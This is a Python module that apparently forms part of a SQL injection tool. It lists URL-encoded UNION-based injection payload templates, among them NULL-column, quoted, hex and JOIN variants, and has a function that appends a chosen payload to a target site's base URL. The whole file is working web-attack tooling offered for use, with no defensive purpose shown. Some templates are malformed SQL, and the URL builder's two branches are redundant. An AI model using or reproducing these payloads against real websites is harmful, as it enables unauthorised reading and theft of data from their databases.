"""Union Statement path templates."""

UNION_METHODS = [
    {"id": "union_select_123", "label": "UNION SELECT 1,2,3", "mode": "simple",
     "template": "UNION+SELECT+1,2,{}--+-"},
    {"id": "4x_method", "label": "4X METHOD", "mode": "simple",
     "template": "UNION+SELECT+NULL,NULL,NULL,NULL+FROM+dual--+-"},
    {"id": "union_select_null", "label": "UNION SELECT null,null,null", "mode": "simple",
     "template": "UNION+SELECT+{}--+-"},
    {"id": "union_select_quoted", "label": "UNION SELECT '1','2','3'", "mode": "simple",
     "template": "UNION+SELECT+'{}','2','3'--+-"},
    {"id": "union_select_1", "label": "UNION(SELECT(1))", "mode": "simple",
     "template": "UNION(SELECT({}))--+-"},
    {"id": "union_select_bof", "label": "UNION SELECT BOF", "mode": "simple",
     "template": "UNION+SELECT+BOF+{}--+-"},
    {"id": "join_method", "label": "JOIN METHOD", "mode": "cumulative",
     "template": "JOIN+{}--+-"},
    {"id": "union_select_haxor", "label": "UNION SELECT 0X (HAXOR)", "mode": "simple",
     "template": "UNION+SELECT+0X{}--+-"},
    {"id": "union_select_tilde", "label": "UNION SELECT ~1,~2,~3", "mode": "simple",
     "template": "UNION+SELECT+{}--+-"},
]


def get_method(method_id: str):
    for m in UNION_METHODS:
        if m["id"] == method_id:
            return m
    return None


def build_full_template(base_url: str, method_id: str) -> str:
    m = get_method(method_id)
    if m is None:
        raise ValueError(f"Unknown method: {method_id}")
    if "{}" not in m["template"]:
        return base_url.rstrip("/") + "+" + m["template"]
    return base_url.rstrip("/") + "+" + m["template"]
